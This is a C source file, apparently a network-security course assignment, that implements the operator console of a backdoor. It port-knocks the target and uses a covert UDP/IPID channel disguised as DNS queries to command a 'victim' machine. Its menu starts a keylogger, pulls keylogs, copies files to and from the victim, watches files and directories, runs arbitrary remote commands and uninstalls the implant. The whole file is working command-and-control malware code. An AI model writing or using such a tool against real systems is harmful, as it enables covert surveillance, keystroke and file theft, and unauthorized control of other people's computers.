/*
 * commander_menu.c
 * Updated Commander with full menu as required by COMP 8505 assignment.
 *
 * Features:
 *   - Interactive menu with all required options
 *   - Port knock on Connect
 *   - DNS-query style covert channel (IPID) for all communication
 *   - Receiver thread for replies from victim
 *
 * Most commands are sent as simple text messages over the raw UDP/IPID channel.
 * The victim side must be extended to handle the new commands (see comments below).
 *
 * Build:
 *   gcc -Wall -Wextra -O2 -o commander commander_menu.c raw.c pcap.c port_knock.c -lpcap
 *
 * Run example:
 *   sudo ./commander 192.168.1.100 192.168.1.50 53 eth0 4002
 */

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <pthread.h>
#include <unistd.h>

#include "raw.h"
#include "pcap.h"
#include "port_knock.h"

#define MAX_INPUT 8192
#define MAX_FILENAME 256

typedef struct {
    const char *interface_name;
    const char *reply_port;
} receiver_args_t;

static volatile int connected = 0;
static raw_send_config_t cfg;
static receiver_args_t rx_args;
static pthread_t rx_thread;

static void on_reply(const char *msg) {
    printf("\n[Victim] %s\n", msg);
    printf("commander> ");
    fflush(stdout);
}

static void *receiver_thread_main(void *arg) {
    receiver_args_t *rx = (receiver_args_t *)arg;
    
    if (pcap_receive_messages(rx->interface_name, rx->reply_port, cfg.dst_ip, on_reply) != 0) {        fprintf(stderr, "Commander receiver failed\n");
    }
    return NULL;
}

static void print_menu(void) {
    printf("\n=== Commander Menu ===\n");
    printf("  1. Connect to victim          (port knock + start session)\n");
    printf("  2. Disconnect from victim\n");
    printf("  3. Uninstall from victim\n");
    printf("  4. Start keylogger on victim\n");
    printf("  5. Stop keylogger on victim\n");
    printf("  6. Transfer keylog from victim\n");
    printf("  7. Transfer file TO victim    (PUT:filename)\n");
    printf("  8. Transfer file FROM victim  (GET:filename)\n");
    printf("  9. Watch a file on victim\n");
    printf(" 10. Watch a directory on victim\n");
    printf(" 11. Run command on victim      (RUN:command)\n");
    printf("  0. Quit\n");
    printf("========================\n");
    printf("commander> ");
    fflush(stdout);
}

static void do_connect(void) {
    if (connected) {
        printf("Already connected.\n");
        return;
    }

    printf("Sending port knock sequence...\n");
    int knock_ports[] = {7001, 7002, 7003};

    if (send_port_knock_sequence(cfg.dst_ip, knock_ports, 3) != 0) {
        fprintf(stderr, "Failed to send port knock\n");
        return;
    }

    printf("Starting reply listener on interface %s port %s...\n",
           rx_args.interface_name, rx_args.reply_port);

    if (pthread_create(&rx_thread, NULL, receiver_thread_main, &rx_args) != 0) {
        perror("pthread_create receiver");
        return;
    }

    connected = 1;
    printf("Connected to victim. Session active.\n");
}

static void do_disconnect(void) {
    if (!connected) {
        printf("Not connected.\n");
        return;
    }

    // In a real implementation you could send a DISCONNECT command first
    printf("Disconnecting...\n");
    connected = 0;

    // Note: Proper thread cancellation would be better in production code
    printf("Session ended. You can reconnect later.\n");
}

static void send_command(const char *cmd) {
    if (!connected) {
        printf("Not connected. Use option 1 first.\n");
        return;
    }

    printf("Sending: %s\n", cmd);
    if (raw_send_message(&cfg, cmd) != 0) {
        fprintf(stderr, "Failed to send command\n");
    }
}

static void do_start_keylogger(void) {
    char device[128];
    printf("Enter keyboard device path (e.g. /dev/input/event3): ");
    fflush(stdout);
    if (fgets(device, sizeof(device), stdin) == NULL) return;
    device[strcspn(device, "\n")] = '\0';

    if (strlen(device) == 0) {
        printf("No device entered.\n");
        return;
    }

    char cmd[MAX_INPUT];
    snprintf(cmd, sizeof(cmd), "START_KEYLOG:%s", device);
    send_command(cmd);
}

static void do_transfer_file_to_victim(void) {
    char filename[MAX_FILENAME];
    printf("Enter local filename to send to victim: ");
    fflush(stdout);
    if (fgets(filename, sizeof(filename), stdin) == NULL) return;
    filename[strcspn(filename, "\n")] = '\0';

    if (strlen(filename) == 0) {
        printf("No filename entered.\n");
        return;
    }

    // Step 1: Tell victim the original filename
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "PUT_FILE:%s", filename);
    send_command(cmd);

    sleep(1);   // small delay so victim processes the filename first

    // Step 2: Send the actual file bytes
    printf("Sending file content of \"%s\"...\n", filename);
    if (raw_send_file(&cfg, filename) != 0) {
        fprintf(stderr, "File transfer failed\n");
    } else {
        printf("File sent successfully.\n");
    }
}

static void do_transfer_file_from_victim(void) {
    char filename[MAX_FILENAME];
    printf("Enter filename on victim to retrieve: ");
    fflush(stdout);
    if (fgets(filename, sizeof(filename), stdin) == NULL) return;
    filename[strcspn(filename, "\n")] = '\0';

    if (strlen(filename) == 0) {
        printf("No filename entered.\n");
        return;
    }

    char cmd[MAX_INPUT];
    snprintf(cmd, sizeof(cmd), "GET_FILE:%s", filename);
    send_command(cmd);
    printf("Requested file from victim. Watch for incoming transfer...\n");
}

static void do_watch_file(void) {
    char path[MAX_FILENAME];
    printf("Enter path of file to watch on victim: ");
    fflush(stdout);
    if (fgets(path, sizeof(path), stdin) == NULL) return;
    path[strcspn(path, "\n")] = '\0';

    if (strlen(path) == 0) return;

    char cmd[MAX_INPUT];
    snprintf(cmd, sizeof(cmd), "WATCH_FILE:%s", path);
    send_command(cmd);
}

static void do_watch_directory(void) {
    char path[MAX_FILENAME];
    printf("Enter directory path to watch on victim: ");
    fflush(stdout);
    if (fgets(path, sizeof(path), stdin) == NULL) return;
    path[strcspn(path, "\n")] = '\0';

    if (strlen(path) == 0) return;

    char cmd[MAX_INPUT];
    snprintf(cmd, sizeof(cmd), "WATCH_DIR:%s", path);
    send_command(cmd);
}

static void do_run_command(void) {
    char cmdline[MAX_INPUT];
    printf("Enter command to run on victim: ");
    fflush(stdout);
    if (fgets(cmdline, sizeof(cmdline), stdin) == NULL) return;
    cmdline[strcspn(cmdline, "\n")] = '\0';

    if (strlen(cmdline) == 0) return;

    char cmd[8192];                    // ← bigger buffer to avoid warning
    int len = snprintf(cmd, sizeof(cmd), "RUN:%s", cmdline);
    if (len >= (int)sizeof(cmd)) {
        printf("Warning: Command was too long and got truncated.\n");
    }
    send_command(cmd);
}

int main(int argc, char *argv[]) {
    char input[MAX_INPUT];
    int choice;

    if (argc != 6) {
        fprintf(stderr,
            "Usage: sudo %s <src_ip> <victim_ip> <victim_port> <interface> <reply_port>\n"
            "Example: sudo %s 127.0.0.1 127.0.0.1 53 lo 4002\n",
            argv[0], argv[0]);
        return EXIT_FAILURE;
    }

    memset(&cfg, 0, sizeof(cfg));
    cfg.src_ip     = argv[1];
    cfg.dst_ip     = argv[2];
    cfg.dst_port   = (uint16_t)atoi(argv[3]);
    cfg.src_port   = DEFAULT_RAW_SRC_PORT;
    cfg.ttl        = DEFAULT_RAW_TTL;

    rx_args.interface_name = argv[4];
    rx_args.reply_port     = argv[5];

    printf("DNS-query covert channel Commander ready.\n");
    printf("Victim IP: %s:%u\n", cfg.dst_ip, cfg.dst_port);
    printf("Using interface %s for replies on port %s\n\n",
           rx_args.interface_name, rx_args.reply_port);

    while (1) {
        print_menu();

        if (fgets(input, sizeof(input), stdin) == NULL) {
            break;
        }

        // Allow both number and direct commands for convenience
        if (sscanf(input, "%d", &choice) != 1) {
            // Try direct command style (backward compatible)
            input[strcspn(input, "\n")] = '\0';
            if (strcmp(input, "/quit") == 0 || strcmp(input, "0") == 0) {
                break;
            }
            if (strncmp(input, "PUT:", 4) == 0) {
                // old style still works
                const char *filename = input + 4;
                if (connected && strlen(filename) > 0) {
                    printf("Sending file: %s\n", filename);
                    raw_send_file(&cfg, filename);
                }
            } else if (strlen(input) > 0) {
                send_command(input);
            }
            continue;
        }

        switch (choice) {
            case 1:  do_connect(); break;
            case 2:  do_disconnect(); break;
            case 3:  send_command("UNINSTALL"); break;
            case 4:  do_start_keylogger(); break;
            case 5:  send_command("STOP_KEYLOG"); break;
            case 6:  send_command("GET_KEYLOG"); break;
            case 7:  do_transfer_file_to_victim(); break;
            case 8:  do_transfer_file_from_victim(); break;
            case 9:  do_watch_file(); break;
            case 10: do_watch_directory(); break;
            case 11: do_run_command(); break;
            case 0:
                printf("Exiting commander.\n");
                return EXIT_SUCCESS;
            default:
                printf("Invalid choice.\n");
        }
    }

    printf("Commander shutting down.\n");
    return EXIT_SUCCESS;
}
